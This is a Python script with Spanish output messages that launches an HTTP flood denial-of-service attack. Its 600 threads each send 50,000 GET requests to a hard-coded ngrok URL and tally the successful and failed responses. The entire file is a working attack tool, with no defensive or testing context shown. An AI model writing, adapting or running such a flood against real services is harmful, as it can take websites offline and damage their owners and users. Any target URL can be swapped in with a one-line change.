import requests
import threading
import time

TARGET_URL = "https://passion-overreact-dork.ngrok-free.dev"

REQUESTS_PER_THREAD = 50000
THREADS = 600

success = 0
failed = 0

lock = threading.Lock()

def attack():
    global success, failed

    for _ in range(REQUESTS_PER_THREAD):
        try:
            response = requests.get(TARGET_URL, timeout=3)

            with lock:
                if response.status_code == 200:
                    success += 1
                else:
                    failed += 1

        except Exception:
            with lock:
                failed += 1

def main():
    start = time.time()

    threads = []

    print(f"[+] Iniciando HTTP Flood")
    print(f"[+] Threads: {THREADS}")
    print(f"[+] Requests por thread: {REQUESTS_PER_THREAD}")

    for _ in range(THREADS):
        t = threading.Thread(target=attack)
        t.start()
        threads.append(t)

    for t in threads:
        t.join()

    end = time.time()

    print("\n===== RESULTADOS =====")
    print(f"Requests exitosas: {success}")
    print(f"Requests fallidas: {failed}")
    print(f"Tiempo total: {end - start:.2f} segundos")

if __name__ == "__main__":
    main()
